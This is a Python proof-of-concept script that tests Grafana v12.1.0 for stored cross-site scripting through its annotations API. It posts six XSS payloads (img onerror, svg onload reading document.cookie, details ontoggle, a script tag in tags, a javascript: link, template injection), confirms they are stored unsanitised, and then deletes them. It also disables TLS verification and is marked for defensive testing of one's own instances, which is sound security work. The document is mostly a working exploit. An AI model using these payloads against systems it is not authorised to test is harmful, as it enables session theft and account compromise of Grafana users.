#!/usr/bin/env python3
"""
VULN-010: Grafana Stored XSS via Annotations
Grafana v12.1.0 - Annotation text/tags stored without server-side sanitization

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_stored_xss(base_url, auth_token, dashboard_uid=None):
    """Test stored XSS via annotations"""
    session = requests.Session()
    session.verify = False

    if auth_token.startswith("glsa_"):
        session.headers["Authorization"] = f"Bearer {auth_token}"
    else:
        session.cookies.set("grafana_session", auth_token)

    xss_payloads = [
        {
            "name": "IMG onerror",
            "text": '<img src=x onerror="alert(document.domain)">',
            "tags": ["test"],
        },
        {
            "name": "SVG onload",
            "text": '<svg onload="alert(document.cookie)">',
            "tags": ["test"],
        },
        {
            "name": "Event handler in tag",
            "text": '<details open ontoggle="alert(1)"><summary>click</summary>xss</details>',
            "tags": ["test"],
        },
        {
            "name": "XSS in tags array",
            "text": "Normal annotation text",
            "tags": ['<script>alert("xss")</script>', "normal-tag"],
        },
        {
            "name": "Markdown link XSS",
            "text": '[Click me](javascript:alert(document.domain))',
            "tags": ["test"],
        },
        {
            "name": "Template injection",
            "text": "{{constructor.constructor('alert(1)')()}}",
            "tags": ["test"],
        },
    ]

    print("=== Grafana Stored XSS via Annotations PoC ===\n")

    created_ids = []
    for payload in xss_payloads:
        body = {
            "text": payload["text"],
            "tags": payload["tags"],
            "time": 1700000000000,
            "timeEnd": 1700000001000,
        }
        if dashboard_uid:
            body["dashboardUID"] = dashboard_uid
            body["panelId"] = 1

        r = session.post(
            f"{base_url}/api/annotations",
            json=body,
        )

        if r.status_code == 200:
            ann_id = r.json().get("id", "unknown")
            created_ids.append(ann_id)
            print(f"[+] Created annotation {ann_id}: {payload['name']}")
            print(f"    Text: {payload['text'][:80]}")
        else:
            print(f"[-] Failed '{payload['name']}': HTTP {r.status_code} - {r.text[:100]}")

    # Verify annotations are stored
    print(f"\n[*] Verifying stored annotations...")
    for ann_id in created_ids:
        r = session.get(f"{base_url}/api/annotations/{ann_id}")
        if r.status_code == 200:
            stored_text = r.json().get("text", "")
            if "<" in stored_text or "{{" in stored_text:
                print(f"  [!] Annotation {ann_id}: XSS payload stored without sanitization")
                print(f"      Stored: {stored_text[:100]}")

    # Cleanup
    print(f"\n[*] Cleaning up {len(created_ids)} test annotations...")
    for ann_id in created_ids:
        session.delete(f"{base_url}/api/annotations/{ann_id}")
    print("[*] Done")


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 stored_xss_annotations.py <grafana_url> <api_key|session> [dashboard_uid]")
        sys.exit(1)

    dashboard_uid = sys.argv[3] if len(sys.argv) > 3 else None
    test_stored_xss(sys.argv[1], sys.argv[2], dashboard_uid)
